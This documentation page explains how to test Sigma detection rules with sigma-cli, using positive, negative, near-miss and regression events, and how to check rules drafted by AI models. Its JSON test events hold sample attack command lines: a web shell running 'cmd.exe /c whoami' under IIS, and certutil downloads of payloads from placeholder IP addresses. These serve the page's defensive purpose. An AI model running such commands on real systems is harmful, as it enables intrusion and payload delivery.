---
icon: test
title: Testing detections
description: Keep events that must match, events that must not and near misses next to every rule, turn every miss into a regression test, and know what these tests can't prove.
---

A rule for spotting commands run through a web shell can pass its first test for the wrong reason. If you write the sample event yourself, it's easy to make the same assumption twice about how the web server records the command.

A useful test set gives you more than one way to find out where your assumptions are wrong. Alongside an example of the attack, include some ordinary work from the same machines. Pick at least one benign event that comes close enough to the attack to tell you which part of the rule keeps it out.

The table shows how those cases fit into a set of four kinds of test you can run with sigma-cli before each rule change. The fourth kind comes from experience. Whenever an event exposes a bug, keep it so you'll know if the same mistake comes back.

| Test | Event | Fails when |
| --- | --- | --- |
| Positive | The technique as the log source records it, ideally from a [recording](#recorded-attacks) | The rule misses the attack |
| Negative | Ordinary activity from the same log source in your estate | The rule fires on normal work |
| Near miss | Benign activity that shares most of the attack's values, such as the right parent with a harmless child | A rule that needed two fields matches on one |
| Regression | An event that once exposed a miss, a false positive or a backend bug | A later edit brings the bug back |

Follow the rule through the diagram to see where those tests end. Once the query reaches the SIEM, several more things have to happen before an analyst sees an alert.

<Flow title="Ground each test covers" :steps="[
  { label: 'Sigma rule', kind: 'file', sub: 'positive, negative, near miss, regression', group: 'sigma-cli in CI', accent: true, icon: 'rule' },
  { label: 'Backend conversion', kind: 'process', sub: 'the query the SIEM receives', group: 'sigma-cli in CI' },
  { label: 'SIEM fields', kind: 'field', sub: 'parsed by your ingest pipeline', group: 'Production SIEM', etl: ['transform'] },
  { label: 'Schedule and look-back', kind: 'service', group: 'Production SIEM' },
  { label: 'Alert queue', kind: 'service', sub: 'checked by deployment validation', group: 'Production SIEM' },
]" />

Testing the Sigma rule tells you whether its logic works on those events. In production your SIEM runs the converted query against its own parsed fields, on a schedule, and routes the result to a queue. [Deployment validation](/docs/detection-as-code/deployment) checks what happens after conversion. [Automated testing](/docs/detection-as-code/testing) runs both sets of checks on each pull request.

## A rule tested against its guess

It's easy to picture IIS starting `whoami.exe` directly and write a test that shows just that. Many web shells pass a command to `cmd.exe /c` first. Compare the first two events below and pay attention to which program appears as the child in each one.

> [!TASK] Fix the rule
> The events bar shows one event behaving unexpectedly. Before reading on, change the rule until every event behaves as expected, without matching the ASP.NET compiler.

```sigma live tutorial focus="7-11"
title: Commands started by a web server
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\w3wp.exe'
      - '\httpd.exe'
      - '\tomcat9.exe'
    Image|endswith: '\whoami.exe'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "Hand-written guess, whoami straight from IIS", "Computer": "WEB01.contoso.com", "ParentImage": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "Image": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami"},
  {"_expect": true, "_note": "Web shell runs the command through cmd.exe", "Computer": "WEB01.contoso.com", "ParentImage": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c whoami"},
  {"_expect": false, "_note": "ASP.NET compiles a page on first request", "Computer": "WEB01.contoso.com", "ParentImage": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "Image": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe", "CommandLine": "csc.exe /noconfig /fullpaths @\"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Temporary ASP.NET Files\\root\\a1b2c3\\d4e5f6.cmdline\""},
  {"_expect": false, "_note": "An administrator runs whoami in a console", "Computer": "WEB01.contoso.com", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /groups"}
]
```

> [!SUCCESS]- Show the answer
> The second event's process is `cmd.exe`, so the `Image` list misses it. Adding the shells fixes it, and the compiler event shows the rule didn't widen to every child of IIS.
>
> ```diff [rules/web-server-shell.yml]
> -    Image|endswith: '\whoami.exe'
> +    Image|endswith:
> +      - '\whoami.exe'
> +      - '\cmd.exe'
> +      - '\powershell.exe'
> ```

A rule that tested only the parent or only the process would fire on the third or fourth event. Both are near misses, sharing one field with the attack, `w3wp.exe` as the parent or `whoami.exe` as the process.

## Running the tests

A month from now, someone editing a different rule for the same web server may need those near misses too. In the layout used by [Automated testing](/docs/detection-as-code/testing#repository), each rule has its own attack file of examples it should match, named after the rule. The benign file belongs to the log source, so the rules that read that source can share the negatives and near misses.

```bash
# Every line of the attack file must match
sigma match -q --filter filters/ --product windows --category process_creation \
  -F jsonl -e tests/attacks/web-server-shell.jsonl rules/web-server-shell.yml

# No rule may match any benign line
sigma match --filter filters/ --product windows --category process_creation \
  --fail-on-match -e tests/benign/windows.jsonl rules/
```

Run the tests with the same `--filter filters/` option you use at conversion. That way, if a new [filter](/docs/filtering) excludes the web shell along with the routine activity, the attack test will tell you before you deploy the change.

There's one gap in that check. If the attack file is missing, the rule could get through the build without matching anything. Have the build fail when it can't find the file.

```bash [scripts/check-tests.sh]
status=0
for rule in rules/*.yml; do
  name=$(basename "$rule" .yml)
  [ -s "tests/attacks/$name.jsonl" ] || { echo "no attack events: $rule"; status=1; }
done
exit $status
```

Vendor-managed rules can't be replayed this way. They get [canary atomics](/docs/detection-as-code/deployment#atomics-on-canary-hosts) only.

## Recorded attacks

```text
tests/
  recorded/
    T1003.001/
      atomic-comsvcs-minidump.evtx    lab run, Sysmon and Security
      expected.txt                    rule ids that must fire
```

One way to catch an assumption like the one about IIS is to start with an event the agent wrote. You can use [Atomic Red Team](https://github.com/redcanaryco/atomic-red-team) to run a test for the technique you're interested in, or look through the roughly 200 Windows recordings in [EVTX-ATTACK-SAMPLES](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES).

`sigma match` reads EVTX and works out the log source from the channel and event ID, so a recording needs no conversion. Compare the rule titles it prints with `expected.txt`, as the [attack check](/docs/detection-as-code/testing#attack-check) compares counts, and a recording becomes a positive test that fails the pull request.

```bash
sigma match -q --filter filters/ -e tests/recorded/T1003.001/atomic-comsvcs-minidump.evtx rules/
```

<Cards>
<Card href="/docs/labs">Recorded attacks on Windows, Linux and macOS, with every event they logged.</Card>
<Card href="/docs/labs/tests">Three ways to act out one behaviour, and a harmless look-alike.</Card>
</Cards>

## Regression tests

Suppose an incident reveals that your web shell rule missed an attack. Before fixing the rule, put the missed event in its attack file and check that you can reproduce the failure. If the problem was a false positive, add the event to the benign file instead. For a conversion bug, keep the example in the attack file of the rule that exposed it.

The [attack check](/docs/detection-as-code/testing#attack-check) shows how this works for a web shell running under nginx. The next person to review the list of processes can see why it includes `nginx.exe`.

Regressions also arrive without a commit to `rules/`. A backend release rewrites the query, a filter widens, or an ATT&CK release revokes a tag. [Automated testing](/docs/detection-as-code/testing#conversion-tests) catches the first, and the [weekly rerun](/docs/health#rerunning-every-week) catches changes upstream.

## Model-written rules

Have the model write Sigma. A short rule is far easier to review than 891 characters of generated query. Models write SPL and KQL in seconds, and Microsoft's own documentation asks you to [review the generated query](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant) before acting on it. Models also mix schemas, and the draft below shows the usual result, with sensible tags and level and a field name that exists nowhere.

```sigma live exercise targets="kusto@microsoft_xdr,splunk,esql" fails="kusto@microsoft_xdr" focus="9-12"
title: Certutil downloads a file
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLineArguments|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

Defender XDR refuses to convert this rule because the `microsoft_xdr` pipeline checks the fields against `DeviceProcessEvents`. Splunk and ES|QL both produce queries. A Splunk search can return nothing for an unknown field, while ES|QL may reject the query when it resolves the fields against the index mapping.

Before reading on, compare the field in the editor with the event the rule should match and try to correct its name.

## Catching it before deployment

> [!SUCCESS]- Show the answer
> You fix it with `CommandLine`, which is the [taxonomy](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md) name for the command line in process creation events.

```sigma live targets="kusto@microsoft_xdr,splunk,esql" focus="9-12"
title: Certutil downloads a file
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

Your strict pipeline only catches names that exist nowhere, which leaves you open to a harder mistake. A model fluent in Defender KQL may write `ProcessCommandLine`, which is a real column, and `microsoft_xdr` passes it through as `ProcessCommandLine contains "urlcache"`. On Splunk the same name becomes a field Sysmon data doesn't have. Only the test events, written in the Sigma schema, fail on every target, so each gate below catches something the others miss.

| Gate | Catches |
| --- | --- |
| `sigma check` | Invented ATT&CK tags such as `attack.t1218.099` |
| A pipeline that [fails on unmapped fields](/docs/data-quality/field-mapping#failing-on-unknown-fields) | Field names that exist nowhere, for one SIEM |
| Graded test events | Real field names from the wrong schema, on every SIEM |

> [!WARNING] A clean conversion is not a working rule
> Most backends turn any field name into a query. Treat "it converted" as a syntax check only.

## Grounding the model

Give the model the threat report, the closest [SigmaHQ rules](https://github.com/SigmaHQ/sigma) and the log source's field list when you ask for a rule. Ask for `falsepositives`, `level` and graded events that you can run. The research points the same way. [SigmaGen](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf) and [SIGMERGE](https://www.usenix.org/conference/usenixsecurity26/presentation/cai) both start from known good rules, because general models get the syntax and the ATT&CK mappings wrong when left to themselves.

> [!FIELD] Microsoft, 2026
> Removing the tools that ground an agent in real schemas and data made every model worse in Microsoft's [CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/). It scores agents that read a threat report and write Sigma and KQL against emulated attacks.

Leave the conversion to a backend. It gives the same query for the same rule, pipeline and version, so you test it once. A model translating SPL to KQL may answer differently each day. Once the draft exists, run `sigma check`, convert with a strict pipeline, test against the rule's events and a sample of real data, and review the Sigma diff in a pull request like any other change to `rules/`.

<Cards>
<Card href="/docs/detection-as-code/testing#workflow" title="CI workflow">The workflow file that runs these checks.</Card>
<Card href="/docs/detection-as-code/testing#conversion-tests" title="Conversion tests">Catch a backend upgrade that rewrites the query.</Card>
</Cards>

## References

- [sigma-cli](https://github.com/SigmaHQ/sigma-cli)
- [Atomic Red Team](https://github.com/redcanaryco/atomic-red-team)
- [EVTX-ATTACK-SAMPLES](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES)
- [Microsoft: Analyzing attacks taking advantage of the Exchange Server vulnerabilities](https://www.microsoft.com/en-us/security/blog/2021/03/25/analyzing-attacks-taking-advantage-of-the-exchange-server-vulnerabilities/)
- [Sigma taxonomy appendix](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md)
- [Microsoft: Security Copilot query assistant in advanced hunting](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant)
- [Microsoft: CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/)
- [Cai et al., From Texts to Rules (USENIX Security 2026)](https://www.usenix.org/conference/usenixsecurity26/presentation/cai)
- [MITRE CTID: SigmaGen (APAC workshop, 2025)](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf)
